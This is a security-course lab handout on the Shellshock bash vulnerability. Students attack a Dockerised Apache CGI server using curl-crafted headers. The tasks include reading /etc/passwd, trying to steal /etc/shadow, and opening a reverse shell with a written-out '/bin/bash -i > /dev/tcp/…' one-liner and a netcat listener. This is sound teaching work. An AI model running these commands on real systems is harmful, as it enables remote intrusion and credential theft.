# Lab 2: Shellshock Attack

*Adapted from SEED Labs: A Hands-on Lab for Security Education.*

On September 24, 2014, a severe vulnerability in bash was identified. Nicknamed *Shellshock*, this vulnerability can exploit many systems and be launched either remotely or from a local machine. In this lab, students will work on this attack to better understand the Shellshock vulnerability. The learning objective of this lab is for students to get first-hand experience with this interesting attack, understand how it works, and think about more general lessons that we can take aware from this attack. The first version of this lab was developed on September 29, 2014, just five days after the attack was reported.

This lab covers the following topics:

- Shellshock
- Environment variables
- Function definitions in bash
- Apache and CGI programs

## Submission Instructions
The lab report is to help me see that you did the lab and followed the instructions. For each task, you should include a screenshot to show you completed the task. If the task asks you to write down observations, you should also include those in your lab report. For the tasks that requires you to do some thinking and find ways to exploit a program, you should write a brief description about your approach and the steps you took to get your output. This is a lab report taken from a previous offering of this course. This is a good example of how you should format your lab report: <a href="https://www.cs.montana.edu/revelle/csci476/files/SampleLabReport.pdf">Example Report</a>.

Once you are ready, submit your lab report **AS A PDF** to the corresponding Brightspace assignment item.

## Resources
- Code related to this lab can be found in our <a href="https://github.com/drone29a/csci476-code">class’s GitHub repository</a>. Specifically, see `02_shellshock/`.
- The <a href="https://www.minttm.com/takeover-shellshocker-net">shellshcoker.net website</a> <em>(includes links to relevant CVEs)</em>
- A nice write-up: <a href="https://www.troyhunt.com/everything-you-need-to-know-about2/">Everything you need to know about the Shellshock Bash bug</a>
- <a href="https://security.stackexchange.com/a/68450">Where is Bash Shellshock vulnerability in source code? (StackExchange)</a> has a nice summary of the vulnerable code details about early patches.
- Chapter 3 in the <a href="https://www.handsonsecurity.net">SEED Textbook</a>.
- A related <a href="https://www.handsonsecurity.net/video.html">video lecture</a> (Udemy course) recorded by Kevin Du.

## Environment Setup
This lab uses a new approach that is dependent on docker/containers. The transition to containers was meant to make the setup for this lab easier. (Old versions of network and web security labs required multiple VMs—containers are much more lightweight and easy to work with.) If, however, you encounter any issues, please let me know, and we can work to troubleshoot.

Please follow the rest of this section **very carefully**—it contains critical information to ensure that this lab will work properly.

For reference, here is a link to the official <a href="https://github.com/seed-labs/seed-labs/blob/master/manuals/docker/SEEDManual-Container.md">SEED Manual for Containers</a>.

<blockquote>
If this is the first time you set up a SEED lab environment using containers, it is quite important that you read the user manual.
</blockquote>

### Container Setup and Commands

Please ensure that you have the class repo cloned locally.
Once this is done, navigate to the `02_shellshock/` directory. You should already have this repository cloned from Lab 1.

For example:

``` bash
$ cd ~
$ git clone https://github.com/drone29a/csci476-code.git
$ cd csci-476/02_shellshock
```
We will make use of <a href="https://www.docker.com/resources/what-container"><strong>Docker</strong></a> and <a href="https://docs.docker.com/compose/"><strong>Docker Compose</strong></a> to make working with containers easy.

``` bash
# First, build the container
$ docker compose build    # If "docker compose" doesn't work, try "docker-compose"

# Next, start/stop the container(s) as needed
$ docker compose up -d    # (-d runs container in the background; i.e., detached)
$ docker compose down     # Shut down the container
```

In general for our labs, we will create and start containers that will run in the background (i.e., use the `-d` flag when bringing your container up).

At times we may need to run commands on a container — docker makes it pretty easy to attach to a container running in the background and get a shell on that container. To run commands on a specific container, we first need to use the `docker ps` command to find out the ID of the container, and then we can use `docksh` to start a shell on that container.

If you are not using a SEED VM, you will need to add some bash aliases to your `~/.bashrc` file.

{% raw %}
``` bash
# For docker
alias dcbuild='docker-compose build'
alias dcup='docker-compose up'
alias dcdown='docker-compose down'
alias dockps='docker ps --format "{{.ID}}  {{.Names}}" | sort -k 2'
docksh() { docker exec -it $1 /bin/bash; }
```
{% endraw %}

Once these aliases are added to the `~/.bashrc` file you will need to either run the command `source ~/.bashrc` or create a new bash shell to make the new command aliases available.

``` bash
$ docker ps -a   # Show all containers (default shows just running)
$ dockps         # Show active containers using custom formatting for docker ps
$ docksh <id>    # Connect to container with <id>

### Examples ###

# The following example shows how to get a shell inside hostC
$ dockps
b1004832e275  hostA-10.9.0.5
0af4ea7a3e2e  hostB-10.9.0.6
9652715c8e0a  hostC-10.9.0.7

# Attach to the container with an ID that starts with "96"
$ docksh 96
root@9652715c8e0a:/#

# NOTE: If a docker command requires a container ID, you do not need to type the entire ID string.
# Typing the first few characters will
# be sufficient so long as it can uniquely identify a container.
```

**Troubleshooting.** If you encounter problems when setting up the lab environment,
please read the <strong>“Common Problems”</strong> section of the <a href="https://github.com/seed-labs/seed-labs/blob/master/manuals/docker/SEEDManual-Container.md">SEED Manual for Containers</a> for potential solutions.
If you still can’t get things figured out, please connect a member of the course staff.

### DNS Settings

> ***NOTE:*** In our setup, the web server container’s IP address is `10.9.0.80`. The hostname of the server is called `www.seedlab-shellshock.com`. We need to map this name to the IP address. Please add the following to the end of the `/etc/hosts` on your lab machine. (You need root privileges to modify this file.)

Your `/etc/hosts` file should contain the following entry:

``` bash
10.9.0.80   www.seedlab-shellshock.com
```

### Web Server and CGI

In this lab, we will carry out various Shellshock attacks targeted at the web server container. Many web servers enable CGI, which is a standard method used to generate dynamic content on web pages and for web applications. Many CGI programs are shell scripts, so before the actual CGI program runs, a shell program will be invoked first, and such an invocation is triggered by users from remote computers. If the shell program is a vulnerable bash program, we can exploit the Shellshock vulnerability to gain privileges on the server.

In our web server container, we have already set up a very simple CGI program (called <code class="language-plaintext highlighter-rouge">vul.cgi</code>).
It simply prints out “Hello World” using a shell script.
The CGI program is located inside Apache’s default CGI folder <code class="language-plaintext highlighter-rouge">/usr/lib/cgi-bin</code>.
<em>(<strong>NOTE:</strong> CGI scripts must be executable.)</em>

<script src="https://emgithub.experienced.dev/embed-v2.js?target=https%3A%2F%2Fgithub.com%2Fdrone29a%2Fcsci476-code%2Fblob%2Fmaster%2F02_shellshock%2Fimage_www%2Fvul.cgi&style=default&type=code&showBorder=on&showLineNumbers=on&showFileMeta=on&showFullPath=on&showCopy=on"></script>

The CGI program uses <code class="language-plaintext highlighter-rouge">/bin/bash_shellshock</code> (note the first line), instead of using <code class="language-plaintext highlighter-rouge">/bin/bash</code>.
    (<code class="language-plaintext highlighter-rouge">/bin/bash_shellshock</code> is just an older version of bash that has been intentionally installed in our SEED environment for this lab. As the name suggests, this version of bash is still vulnerable to Shellshock attacks.)
    The first line in shell scripts is known as a <a href="https://en.wikipedia.org/wiki/Shebang_(Unix)">shebang</a>; this line specifies what shell program should be invoked to run the script.
    In order to carry out Shellshock attacks, we need to use the vulnerable version of bash in this lab.

**CGI Test.**
Before getting started with the lab tasks, make sure that you can access this CGI script.
Before you try this, <em>make sure that the web server container is running!</em> ;-)

There are two main approaches to access the CGI program running on our web server:

- We can use a web browser (within the lab machine) and access the following URL: <a href="http://www.seedlab-shellshock.com/cgi-bin/vul.cgi">http://www.seedlab-shellshock.com/cgi-bin/vul.cgi</a></li>
- We can use the command line program <code class="language-plaintext highlighter-rouge">curl</code>:
``` bash
$ curl http://www.seedlab-shellshock.com/cgi-bin/vul.cgi
```

## Lab Tasks
*This lab has been tested on the pre-built SEED VM (Ubuntu 20.04 VM).*

### Task 1: Experimenting with Bash Functions

<p>The bash program in Ubuntu 20.04 has already been patched, so it is no longer vulnerable to the Shellshock attack.</p>

For the purpose of this lab, we have installed a vulnerable version of bash inside the container (see `/bin/bash_shellshock`). This same program also exists in `csci476-code/02_shellshock/image_www/`. To copy this bash program to your home directory by running the command:
```bash
cp csci476-code/02_shellshock/image_www/bash_shellshock ~
```

<p>Please design an experiment to verify whether <code class="language-plaintext highlighter-rouge">/bin/bash_shellshock</code> is vulnerable to the Shellshock attack.
    Conduct the same experiment on the patched version <code class="language-plaintext highlighter-rouge">/bin/bash</code> and report your observations.</p>

> <p><strong>NOTE:</strong> For this experiment, you can use <code class="language-plaintext highlighter-rouge">docksh &lt;id&gt;</code> to attach to your container.
      Once you have a shell within the terminal, you can create a child shell that runs either <code class="language-plaintext highlighter-rouge">/bin/bash</code> or <code class="language-plaintext highlighter-rouge">/bin/bash_shellshock</code> to conduct your experiment.
      In later tasks you will conduct shellshock attacks from outside the web server container, but for this task it is OK to do this within the container.</p>

### Task 2: Passing Data to Bash via Environment Variables

<p>To exploit a Shellshock vulnerability in a bash-based CGI program, attackers need to pass their data to the vulnerable bash program, and the data needs to be passed via an environment variable.
    In this task, we need to see how we can achieve this goal.
    We have provided another CGI program (<code class="language-plaintext highlighter-rouge">getenv.cgi</code>) on the server to help you identify what user data is translated into environment variables, which are ultimately passed to a CGI program.
    This CGI program prints out all its environment variables for the current process.</p>

<script src="https://emgithub.experienced.dev/embed-v2.js?target=https%3A%2F%2Fgithub.com%2Fdrone29a%2Fcsci476-code%2Fblob%2Fmaster%2F02_shellshock%2Fimage_www%2Fgetenv.cgi&style=default&type=code&showBorder=on&showLineNumbers=on&showFileMeta=on&showFullPath=on&showCopy=on"></script>

<!--
<script src="https://emgithub.com/embed.js?target=https%3A%2F%2Fgithub.com%2Ftraviswpeters%2Fcs476-code%2Fblob%2Fmaster%2F02_shellshock%2Fimage_www%2Fgetenv.cgi&amp;style=github&amp;showBorder=on&amp;showLineNumbers=on&amp;showFileMeta=on"></script>
-->

<h4 id="task-22-passing-data-via-curl">Task 2.1: Passing Data via <code class="language-plaintext highlighter-rouge">curl</code></h4>

<p>If we want to set the environment variable data on the server to arbitrary values,
    we could modify the behavior of the browser so that we can control the HTTP request data… but that sounds like a lot of work…
    Fortunately there is an easier way!
    There is a command-line tool called <code class="language-plaintext highlighter-rouge">curl</code>, which allows users to set/control many of the fields in an HTTP request.</p>

<p>Some of the useful options for <code class="language-plaintext highlighter-rouge">curl</code>:</p>
<ol>
<li>the <code class="language-plaintext highlighter-rouge">-v</code> option will print verbose information about the header of the HTTP request/response;</li>
<li>the <code class="language-plaintext highlighter-rouge">-A</code>, <code class="language-plaintext highlighter-rouge">-e</code>, and <code class="language-plaintext highlighter-rouge">-H</code> options can be used to set specific fields in the header request; you need to figure out what fields are set by each of these options (see below).</li>
</ol>

<p>Please run the commands below (Tasks 2.2.1-2.2.4) and include your findings in your lab report.
    Specifically, please briefly describe what each option does, and provide relevant evidence (e.g., a snippet of output from the HTTP request/response). <b> NOTE: From this point forward, it is assumed that your Docker container is up and running properly.</b></p>

##### Task 2.1.1: The <code class="language-plaintext highlighter-rouge">-v</code> option</h5>

```
$ curl -v www.seedlab-shellshock.com/cgi-bin/getenv.cgi
```

<h5 id="task-222-the--a-option">Task 2.1.2: The <code class="language-plaintext highlighter-rouge">-A</code> option</h5>

```
$ curl -A "my data" -v www.seedlab-shellshock.com/cgi-bin/getenv.cgi
```

<h5 id="task-223-the--e-option">Task 2.1.3: The <code class="language-plaintext highlighter-rouge">-e</code> option</h5>

```
$ curl -e "my data" -v www.seedlab-shellshock.com/cgi-bin/getenv.cgi
```

<h5 id="task-224-the--h-option">Task 2.1.4: The <code class="language-plaintext highlighter-rouge">-H</code> option</h5>

```
$ curl -H "AAAAAA: BBBBBB" -v www.seedlab-shellshock.com/cgi-bin/getenv.cgi
```

### Task 3: Launching the Shellshock Attack

<p>We can now launch the Shellshock attack.
    The attack does not depend on what is in the CGI program, as it targets the bash program, which is invoked before the actual CGI script is executed.
    You should launch your attack targeting the CGI script located at the following URL: <a href="http://www.seedlab-shellshock.com/cgi-bin/vul.cgi">http://www.seedlab-shellshock.com/cgi-bin/vul.cgi</a>.
    <em><strong>Your ultimate objective is to get the server to run an arbitrary command of your choosing.</strong></em></p>

<p>In this task, you are required to use the <code class="language-plaintext highlighter-rouge">curl</code> command to launch the Shellshock attack against the target CGI program.</p>

<p>Each of the following subtasks (3.1-3.6) explicitly identifies your objective.</p>

<p>For each objective, please report:</p>
<ol>
<li>A summary of your approach, with relevant command inputs/outputs</li>
<li>The <code class="language-plaintext highlighter-rouge">curl</code> option you used</li>
<li>The result (i.e., was your attack successful? Why or why not? Other observations?)</li>
</ol>

#### CGI Scripts &amp; Returning Plaintext Output

<p>In this lab we target <a href="https://en.wikipedia.org/wiki/Common_Gateway_Interface">Common Gateway Interface (CGI) scripts</a>
    that use a vulnerable version of bash to generate and return dynamic content from the webserver (e.g., output from the script or another command).
    While it is helpful to be familiar with the CGI, we can get by with just a few insights.</p>

<p>One important note: If your command has a plaintext output, and you want the output returned to you, your output needs to follow a specific format/protocol.
    Most importantly, the returned output must be preceded with a blank line.
    For example, if you want the server to return a list of files in its folder, your command could be structured like this:</p>

```
echo; /bin/ls -l
```

<p>It turns out that you can also include a <a href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Basics_of_HTTP/MIME_types">[media]</a> <a href="https://en.wikipedia.org/wiki/Media_type">[type]</a>
    by setting the <code class="language-plaintext highlighter-rouge">Content-Type</code> field to explicitly state the format of the output that follows
    (e.g., <code class="language-plaintext highlighter-rouge">Content-Type: text/plain</code> indicates that the output is plaintext), which should be followed by an empty line, and then your output.
    For example, see the <code class="language-plaintext highlighter-rouge">getenv.cgi</code> script, which adheres to this format when returning plaintext output consisting of the environment variables.</p>

#### Using Absolute Paths for Commands in Payloads

<p>You must use absolute paths in the payload of your Shellshock attack.
    An exception to this is calling <code class="language-plaintext highlighter-rouge">echo</code> because that is (also) a built-in function in bash.
    <em>Why do you need to use absolute paths for commands?</em>
    Because the <code class="language-plaintext highlighter-rouge">PATH</code> environment variable is not actually set in the shell that gets launched!
    You can verify that <code class="language-plaintext highlighter-rouge">PATH</code> is not set for the shell that your commands run inside by executing <code class="language-plaintext highlighter-rouge">/bin/env</code> as the payload of a Shellshock attack.</p>

Example:
```bash
# this will NOT work!
echo; ls -l

# this will work!
echo; /bin/ls -l
```

#### Task 3.1: Shellshock &amp; Reading A File

<p>Get the server to send back the content of the <code class="language-plaintext highlighter-rouge">/etc/passwd</code> file.</p>

#### Task 3.2: Shellshock &amp; Process Info

<p>Get the server to tell you its process’ user ID. You can use the <code class="language-plaintext highlighter-rouge">/bin/id</code> command to print out the ID information.</p>

#### Task 3.3: Shellshock &amp; Creating A File

<p>Get the server to create a file inside the <code class="language-plaintext highlighter-rouge">/tmp</code> folder.</p>

<p>You will either need to get into the container to verify whether the file was actually created, or use another Shellshock attack to list the contents of the <code class="language-plaintext highlighter-rouge">/tmp</code> folder.</p>

#### Task 3.4: Shellshock &amp; Deleting A File

<p>Get the server to delete the file that you just created inside the <code class="language-plaintext highlighter-rouge">/tmp</code> folder.</p>

#### Task 3.5: Shellshock &amp; Reading A Privileged File

<p>(Try) to “steal” the shadow file <code class="language-plaintext highlighter-rouge">/etc/shadow</code> from the server.</p>

<p>If you got it to work, how did you do it?!</p>

<p>If you couldn’t get it to work, why not?</p>

> <p><strong>Hint:</strong> Really think about it! Should you be able to steal the contents of the shadow file <code class="language-plaintext highlighter-rouge">/etc/shadow</code> from the server? Why or why not?</p>

> <p><strong>Hint:</strong> The information obtained in Task 3.2 could give you a clue…</p>

### Task 4: Getting a Reverse Shell via Shellshock

<p>The Shellshock vulnerability allows attacks to run arbitrary commands on
    the target machine. In real attacks, instead of hard-coding the command
    in the attack, attackers often choose to run a shell command, so they
    can use this shell to run other commands, for as long as the shell
    program is alive. To achieve this goal, attackers need to run a reverse
    shell.</p>

<p>A reverse shell is a shell process started on a machine, with its input
    and output being controlled by somebody from a remote computer.
    Basically, the shell runs on the victim’s machine, but it takes input
    from the attacker machine and also prints its output on the attacker’s machine.
    A reverse shell gives an attacker a convenient way to run commands on a compromised machine.</p>

<p>In this task, <em><strong>you need to demonstrate that you can get a reverse shell</strong></em> from the victim (the web server) back to the attacker’s machine using the Shellshock attack. <b>HINT:</b> We went through the steps for creating a reverse shell on Wednesday 2/8's lecture. You should be able to follow those exact same steps here.</p>

<p>To help you, we summarize some of the major ideas below.</p>

> <p>This example is instructive, but for your attack you need to keep in mind that <strong>the victim is the web server container</strong>, and <strong>the attacker is your SEED VM</strong>.</p>

#### Creating A Reverse Shell

<p>The key idea of a reverse shell is to redirect its standard input, output, and error devices to a network connection,
    so the shell gets its input from the connection, and prints out its output to the connection as well.
    At the other end of the connection is a program run by the attacker;
    the program simply displays whatever comes from the shell at the other end,
    and sends whatever is typed by the attacker to the shell, over the network connection.</p>

<p>A commonly used program by attackers is <code class="language-plaintext highlighter-rouge">netcat</code>, which,
    if running with the <code class="language-plaintext highlighter-rouge">-l</code> option, becomes a TCP server that listens for a connection on the specified port.
    This server program basically prints out whatever is sent by the client, and sends to the client whatever is typed by the user running the server.
    In the following experiment, <code class="language-plaintext highlighter-rouge">netcat</code> (<code class="language-plaintext highlighter-rouge">nc</code> for short) is used to listen for a connection on port <code class="language-plaintext highlighter-rouge">9090</code> (let us focus only on the first line).</p>

``` bash
Attacker(10.9.0.1):$ nc -lnv 9090     # Waiting for reverse shell
Listening on 0.0.0.0 9090
Connection received on 10.0.2.5 39452
Server(10.0.2.5):$                    # <-- Reverse shell from 10.0.2.5.
Server(10.0.2.5):$ ifconfig
ifconfig
enp0s3: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 10.0.2.5  netmask 255.255.255.0  broadcast 10.0.2.255
        ...
```

<p>The above <code class="language-plaintext highlighter-rouge">nc</code> command will block, waiting for a connection.</p>

<p>We now open a separate terminal and directly run the following bash program on the server machine (<code class="language-plaintext highlighter-rouge">10.0.2.5</code> in this example)
    to emulate what attackers would run after compromising the server via the Shellshock attack.
    This bash command will trigger a TCP connection to the attacker machine’s port 9090, and a reverse shell will be created.
    We can see the shell prompt from the above result, indicating that the shell is running on the Server machine;
    we can type the <code class="language-plaintext highlighter-rouge">ifconfig</code> command to verify that the IP address is indeed <code class="language-plaintext highlighter-rouge">10.0.2.5</code>, the one belonging to the Server machine.
    Here is the bash command:</p>

``` bash
Server(10.0.2.5):$ /bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1
```

<p>The above command is representative of one that would normally be executed on a compromised server.
    It can be quite complicated to read terse commands such as these; we provide a detailed explanation below:</p>
<ul>
<li><code class="language-plaintext highlighter-rouge">/bin/bash -i</code>:
    The option <code class="language-plaintext highlighter-rouge">i</code> stands for interactive, meaning that the shell must be interactive (must provide a shell prompt).</li>
<li><code class="language-plaintext highlighter-rouge">&gt; /dev/tcp/10.9.0.1/9090</code>:
    This causes the output device (<code class="language-plaintext highlighter-rouge">stdout</code>) of the shell to be redirected to the TCP connection to <code class="language-plaintext highlighter-rouge">10.9.0.1</code>’s port <code class="language-plaintext highlighter-rouge">9090</code>.
    In <code class="language-plaintext highlighter-rouge">Unix</code> systems, <code class="language-plaintext highlighter-rouge">stdout</code>’s file descriptor is <code class="language-plaintext highlighter-rouge">1</code>.</li>
<li><code class="language-plaintext highlighter-rouge">0&lt;&amp;1</code>:
    File descriptor <code class="language-plaintext highlighter-rouge">0</code> represents the standard input device (<code class="language-plaintext highlighter-rouge">stdin</code>).
    This option tells the system to use the standard output device as the standard input device.
    Since <code class="language-plaintext highlighter-rouge">stdout</code> is already redirected to the TCP connection,
    this option basically indicates that the shell program will get its input from the same TCP connection.</li>
<li><code class="language-plaintext highlighter-rouge">2&gt;&amp;1</code>: File descriptor <code class="language-plaintext highlighter-rouge">2</code> represents standard error (<code class="language-plaintext highlighter-rouge">stderr</code>).
    This causes the error output to be redirected to <code class="language-plaintext highlighter-rouge">stdout</code>, which is the TCP connection.</li>
</ul>

<p><strong>In summary</strong>, the command:</p>
<div class="language-plaintext highlighter-rouge"><div class="highlight"><pre class="highlight"><code>/bin/bash -i &gt; /dev/tcp/10.9.0.1/9090 0&lt;&amp;1 2&gt;&amp;1
</code></pre></div>    </div>
<p>starts a <code class="language-plaintext highlighter-rouge">bash</code> shell on the server machine, with its input coming from a TCP connection, and output going to the same TCP connection.
    In our experiment, when the <code class="language-plaintext highlighter-rouge">bash</code> shell command is executed on <code class="language-plaintext highlighter-rouge">10.0.2.5</code>, it connects back to the <code class="language-plaintext highlighter-rouge">netcat</code> process started on <code class="language-plaintext highlighter-rouge">10.9.0.1</code>.
    This is confirmed via the <code class="language-plaintext highlighter-rouge">Connection from 10.0.2.5 ...</code> message displayed by <code class="language-plaintext highlighter-rouge">netcat</code>.</p>

### Task 5: Using the Patched Bash

<p>Now, let us use a version of the bash program that has already been patched.
    The program <code class="language-plaintext highlighter-rouge">/bin/bash</code> is a patched version.</p>

On the SEED labs VM, replace the first line of the CGI programs (`02_shellshock/image_www/vul.cgi`) to have your CGI programs used the patched version of bash. Instead of `#!/bin/bash_shellshock`, you should change it to `#!/bin/bash`. After you save changes, you need to **rebuild** the docker container. Bring it down with `docker-compose down`, rebuild it with `docker-compose build` and then start it up again when `docker-compose up -d`

<p>Repeat one of the subtasks from task 3 and describe your observations. </p>
